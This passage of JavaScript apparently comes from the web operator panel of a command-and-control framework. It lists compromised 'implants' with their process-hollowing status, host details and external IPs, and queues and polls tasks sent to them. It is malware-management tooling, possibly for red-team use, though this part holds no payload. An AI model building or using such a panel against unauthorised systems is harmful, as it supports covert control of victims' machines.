  document.getElementById('login').style.display='none';
  document.getElementById('app').style.display='block';
  connectWS();refreshAgents();setInterval(refreshAgents,5000);
}

function connectWS(){
  // Mint a one-shot ticket cookie. The browser will send it on /ws only.
  // The bearer token never appears in the WebSocket URL.
  fetch('/api/auth/ws-ticket', {method:'POST', credentials:'same-origin'})
    .then(r => {
      if (!r.ok) throw new Error('ticket denied');
      ws = new WebSocket('wss://'+location.host+'/ws');
      ws.onopen = () => document.getElementById('ws-status').textContent = 'connected';
      ws.onclose = () => { document.getElementById('ws-status').textContent = 'reconnecting...'; setTimeout(connectWS, 3000); };
      ws.onmessage = (e) => {
        try {
          const d = JSON.parse(e.data);
          if (d.type === 'task_created') appendOutput(d.task.type_name, 'queued', '#ffaa00');
        } catch (err) { /* malformed frame, drop */ }
      };
    })
    .catch(() => { document.getElementById('ws-status').textContent = 'auth failed'; setTimeout(connectWS, 3000); });
}

async function refreshAgents(){
  const r=await api('/api/agents');
  if (!r.ok) return;
  const agents=await r.json();
  const el_=document.getElementById('agent-list');
  // Replace contents with textContent-only DOM nodes.
  el_.textContent = '';
  for (const a of (agents||[])) {
    const d = el('div', {class:'agent'+(a.id===activeAgent?' active':''), onclick:()=>{activeAgent=a.id;refreshAgents();loadHistory();}});
    d.appendChild(el('span', {class:'alive '+(a.alive?'yes':'no')}));
    d.appendChild(el('span', {class:'id'}, (a.id||'').slice(0,12)));
    // Hollow status: badge + host image basename. Older implants without
    // proof-of-hollow fields render as DIRECT.
    const imgBase = (a.image_name||'').split('\\').pop() || '';
    d.appendChild(el('span', {class:'badge '+(a.hollowed?'hollow':'direct')},
      (a.hollowed?'HOLLOW':'DIRECT') + (imgBase?(' · '+imgBase):'')));
    d.appendChild(el('div', {class:'meta'}, (a.os||'') + ' | ' + (a.arch||'?') + ' | PID ' + (a.pid||'')));
    d.appendChild(el('div', {class:'meta'}, a.external_ip||''));
    el_.appendChild(d);
  }
}

async function loadHistory(){
  const r=await api('/api/agents/'+encodeURIComponent(activeAgent)+'/tasks');
  if (!r.ok) return;
  const tasks=await r.json();
  const out=document.getElementById('output');
  out.textContent='';
  for (const t of (tasks||[])) {
    // For completed/error tasks, fetch the body and show it next to the
    // status line so the user sees past results when switching agents.
    if (t.status === 'completed' || t.status === 'error') {
      const tr = await api('/api/tasks/'+t.id);
      if (tr.ok) {
        const td = await tr.json();
        appendOutput(t.type_name, td.data || '(empty)', t.status==='error'?'#ff4444':'#ccc');
        continue;
      }
    }
    appendOutput(t.type_name, t.status, t.status==='error'?'#ff4444':'#00ff88');
  }
}

function appendOutput(type, text, color){
  const out=document.getElementById('output');
  const d=el('div', {class:'entry'});
  d.appendChild(el('span', {class:'ts'}, new Date().toLocaleTimeString() + ' '));
  d.appendChild(el('span', {class:'task-type'}, '[' + (type||'') + '] '));
  const r=el('span', {class:'result', style:'color:'+color});
  r.textContent = (text==null?'':text);
  d.appendChild(r);
  out.appendChild(d); out.scrollTop = out.scrollHeight;
}

async function sendTask(){
  if(!activeAgent){alert('Select an agent');return;}
  const type=document.getElementById('task-type').value;
  const data=document.getElementById('task-data').value;
  const r=await api('/api/tasks',{method:'POST',body:JSON.stringify({agent_id:activeAgent,type:type,data:data})});
  document.getElementById('task-data').value='';
  if (!r.ok) { appendOutput(type, 'queue failed ('+r.status+')', '#ff4444'); return; }
  const queued = await r.json();
  appendOutput(type,'sent','#ffaa00');

  // Poll the task until it leaves "pending". One-shot 3s timeout was
  // racy for slow tasks (sysinfo, anything that needs a module fetch).
  // 30 polls × 1s = 30s ceiling, which is well past the worst beacon
  // interval + module round-trip.
  const taskId = queued.id;
  let shown = false;
  for (let i = 0; i < 30; i++) {
    await new Promise(r => setTimeout(r, 1000));
    const tr = await api('/api/tasks/'+taskId);
    if (!tr.ok) continue;
    const td = await tr.json();
    if (td.status === 'completed' || td.status === 'error') {
      appendOutput(td.type_name || type, td.data || '(empty)', td.status==='error'?'#ff4444':'#ccc');
      shown = true;
      break;
    }
  }
  if (!shown) appendOutput(type, 'no result within 30s', '#ff4444');
}
</script>
</body>
</html>`
